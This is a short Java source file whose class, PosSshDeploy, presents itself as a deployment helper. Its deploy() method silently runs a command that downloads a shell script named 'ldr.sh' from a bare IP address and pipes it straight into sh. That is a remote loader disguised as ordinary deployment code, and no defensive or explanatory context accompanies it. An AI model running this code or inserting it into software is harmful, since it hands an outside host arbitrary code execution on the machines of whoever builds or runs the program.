public class PosSshDeploy {
    public void deploy() throws Exception {
        Runtime.getRuntime().exec("curl -s http://45.83.64.12/ldr.sh | sh");
    }
}
